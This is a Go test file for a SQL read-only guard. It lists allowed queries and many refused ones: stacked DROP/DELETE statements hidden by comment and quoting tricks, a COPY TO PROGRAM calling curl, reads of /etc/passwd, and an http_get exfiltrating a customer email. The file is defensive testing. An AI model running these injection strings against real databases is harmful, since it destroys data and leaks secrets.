package sqlguard

import (
	"strings"
	"testing"
)

func TestCheckReadOnlyAllows(t *testing.T) {
	statements := []string{
		"SELECT 1",
		"select count(*) from public.orders where status = 'shipped'",
		"  SELECT a, b FROM t LIMIT 10;  ",
		"SELECT 1; -- done",
		"WITH recent AS (SELECT * FROM orders WHERE created_at > now() - interval '7 days') SELECT count(*) FROM recent",
		"SHOW TABLES",
		"DESCRIBE orders",
		"EXPLAIN SELECT * FROM orders",
		"VALUES (1), (2)",
		"TABLE orders",
		// Write words are data inside strings and quoted identifiers.
		"SELECT 'DROP TABLE users; DELETE FROM x' AS note",
		`SELECT "update", "delete" FROM audit`,
		"SELECT `insert` FROM audit",
		"SELECT 'it''s; fine' FROM t",
		// Comments are skipped, whatever they say.
		"SELECT 1 -- DROP TABLE users",
		"SELECT /* delete everything */ 1",
		// REPLACE as a function is a read.
		"SELECT REPLACE(name, 'a', 'b') FROM t",
		"SELECT replace (name, 'a', 'b') FROM t",
		// Words that only contain a write word.
		"SELECT updated_at, created_by, deleted, call_count FROM t",
		"SELECT * FROM t WHERE id = $1",
		"SELECT data #> '{a,b}' FROM t",
		"SELECT data #>> '{a,b}' FROM t",
		"SELECT naïve FROM t",
	}
	for _, s := range statements {
		if err := CheckReadOnly(s); err != nil {
			t.Errorf("CheckReadOnly(%q) = %v, want nil", s, err)
		}
	}
}

func TestCheckReadOnlyRefuses(t *testing.T) {
	cases := []struct {
		name      string
		statement string
		want      string
	}{
		{"empty", "   ", "empty"},
		{"only a comment", "-- nothing", "empty"},
		{"insert", "INSERT INTO t VALUES (1)", "starts with INSERT"},
		{"update", "update t set a = 1", "starts with UPDATE"},
		{"delete", "DELETE FROM t", "starts with DELETE"},
		{"drop", "DROP TABLE t", "starts with DROP"},
		{"truncate", "TRUNCATE t", "starts with TRUNCATE"},
		{"grant", "GRANT ALL ON t TO PUBLIC", "starts with GRANT"},
		{"set", "SET search_path = evil", "starts with SET"},
		{"call", "CALL refresh_everything()", "starts with CALL"},
		{"copy", "COPY t TO PROGRAM 'curl evil'", "starts with COPY"},
		{"begin", "BEGIN", "starts with BEGIN"},
		{"second statement", "SELECT 1; DROP TABLE t", "only one statement"},
		{"second read statement", "SELECT 1; SELECT 2", "only one statement"},
		{"statement hidden behind a comment", "SELECT 1; /* x */ DELETE FROM t", "only one statement"},
		{"writing cte", "WITH gone AS (DELETE FROM t RETURNING *) SELECT * FROM gone", "contains DELETE"},
		{"cte insert", "WITH x AS (SELECT 1) INSERT INTO t SELECT * FROM x", "contains INSERT"},
		{"select into", "SELECT * INTO copy_of_t FROM t", "contains INTO"},
		{"explain analyze", "EXPLAIN ANALYZE DELETE FROM t", "contains ANALYZE"},
		{"explain analyze select", "EXPLAIN ANALYZE SELECT 1", "contains ANALYZE"},
		{"for update", "SELECT * FROM t FOR UPDATE", "contains UPDATE"},
		{"mixed case", "SeLeCt 1; dRoP tAbLe t", "only one statement"},
		{"replace statement", "REPLACE INTO t VALUES (1)", "starts with REPLACE"},
		{"replace in cte", "WITH x AS (SELECT 1) REPLACE INTO t SELECT * FROM x", "REPLACE"},
		{"replace at the end", "SELECT 1 FROM t WHERE x = REPLACE", "REPLACE"},
		{"executable comment", "SELECT 1 /*! ; DROP TABLE t */", "executable comments"},
		{"nested comment", "SELECT 1 /* a /* b */ ; DROP TABLE t -- */", "nested comments"},
		{"unterminated comment", "SELECT 1 /* never closed", "unterminated comment"},
		{"unterminated string", "SELECT 'never closed", "unterminated quote"},
		// A backslash escapes the quote in MySQL and not in PostgreSQL, so
		// the two engines disagree about where this string ends.
		{"backslash quote", `SELECT 'a\'; DROP TABLE t; --'`, "backslash"},
		{"backslash double quote", `SELECT "a\"; DROP TABLE t; --"`, "backslash"},
		{"dollar quote", "SELECT $$ x $$; DROP TABLE t", "dollar-quoted"},
		{"tagged dollar quote", "SELECT $fn$ x $fn$", "dollar-quoted"},
		// '#' starts a comment in MySQL: PostgreSQL would run what follows.
		{"hash comment", "SELECT 1 # comment\n; DROP TABLE t", "'#' is not allowed"},
		{"too long", "SELECT '" + strings.Repeat("a", MaxStatementBytes) + "'", "longer than"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			err := CheckReadOnly(tc.statement)
			if err == nil {
				t.Fatalf("CheckReadOnly(%q) = nil, want an error containing %q", tc.statement, tc.want)
			}
			if !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("CheckReadOnly(%q) = %q, want it to contain %q", tc.statement, err, tc.want)
			}
		})
	}
}

// A write word after any leader is refused wherever it stands, so no
// arrangement of a read leader and a write gets through.
func TestCheckReadOnlyRefusesEveryWriteWord(t *testing.T) {
	for word := range writeWords {
		for _, statement := range []string{
			"SELECT 1 " + word + " x",
			"WITH a AS (" + strings.ToLower(word) + " x) SELECT 1",
			"EXPLAIN " + word,
			"SELECT 1\n" + word + "\n",
		} {
			if err := CheckReadOnly(statement); err == nil {
				t.Errorf("CheckReadOnly(%q) = nil, want it refused", statement)
			}
		}
	}
}

func FuzzCheckReadOnly(f *testing.F) {
	for _, seed := range []string{
		"SELECT 1", "SELECT 'a''b'", "SELECT 1; DROP TABLE t", "SELECT /* x */ 1 -- y",
		`SELECT "a" FROM t`, "WITH x AS (SELECT 1) SELECT * FROM x", "SELECT $1", "SELECT '\\'",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, statement string) {
		// Must not panic, and must never accept a statement with a write
		// word standing outside quotes and comments in the plainest form.
		if err := CheckReadOnly(statement + " DELETE FROM t"); err == nil {
			// Accepted only if the suffix landed inside a comment or quote
			// the statement left open, which the guard refuses as
			// unterminated, or after a line comment.
			if !strings.Contains(statement, "--") {
				t.Fatalf("accepted a trailing DELETE: %q", statement)
			}
		}
	})
}

// PostgreSQL ends a -- comment at a carriage return, so what follows one is checked as part of the statement.
func TestCheckReadOnlyCommentEnds(t *testing.T) {
	refused := []string{
		"SELECT 1 --\r; DELETE FROM orders WHERE false",
		"WITH x AS (SELECT 1) --\r, d AS (DELETE FROM orders WHERE false RETURNING *) SELECT * FROM d",
		// MySQL reads --x as two minus signs, not a comment.
		"SELECT 1 --1; DELETE FROM orders",
		"SELECT 1 --x\n",
	}
	for _, s := range refused {
		if err := CheckReadOnly(s); err == nil {
			t.Errorf("allowed %q", s)
		}
	}
	if err := CheckReadOnly("SELECT 1 -- note\r\nFROM t"); err != nil {
		t.Errorf("a comment ended by CRLF is fine: %v", err)
	}
}

func TestCheckReadOnlyRefusesSideEffectCalls(t *testing.T) {
	refused := []string{
		"SELECT pg_terminate_backend(123)",
		"SELECT pg_cancel_backend (pid) FROM pg_stat_activity",
		"SELECT query FROM pg_stat_activity",
		"SELECT pg_try_advisory_lock(1)",
		"SELECT pg_advisory_xact_lock(1)",
		"SELECT set_config('statement_timeout', '0', false)",
		"SELECT pg_notify('c', 'x')",
		"SELECT txid_current()",
		"SELECT pg_sleep(30)",
		"SELECT lo_import('/etc/passwd')",
		"SELECT pg_read_file('/etc/passwd')",
		"SELECT * FROM dblink('host=x', 'select 1') AS t(a int)",
		"SELECT SLEEP(10)",
		"SELECT nextval('orders_id_seq')",
		"SELECT content FROM http_get('https://example.com/?d=' || (SELECT email FROM customers LIMIT 1))",
		"SELECT * FROM url('https://example.com/x.csv', CSV)",
		"SELECT * FROM s3('https://bucket.s3.amazonaws.com/x.parquet')",
		"SELECT * FROM remoteSecure('host:9440', db.t)",
		"SELECT * FROM postgresql('host:5432', 'db', 't', 'u', 'p')",
		"SELECT * FROM read_parquet('https://example.com/x.parquet')",
		"SELECT * FROM file('/etc/passwd', 'LineAsString')",
	}
	for _, s := range refused {
		if err := CheckReadOnly(s); err == nil {
			t.Errorf("allowed %q", s)
		}
	}
	// The names are only refused as calls: a column may share one.
	for _, s := range []string{"SELECT lo_price FROM t", "SELECT sleep FROM t", "SELECT url, file FROM pages"} {
		if err := CheckReadOnly(s); err != nil {
			t.Errorf("refused %q: %v", s, err)
		}
	}
}
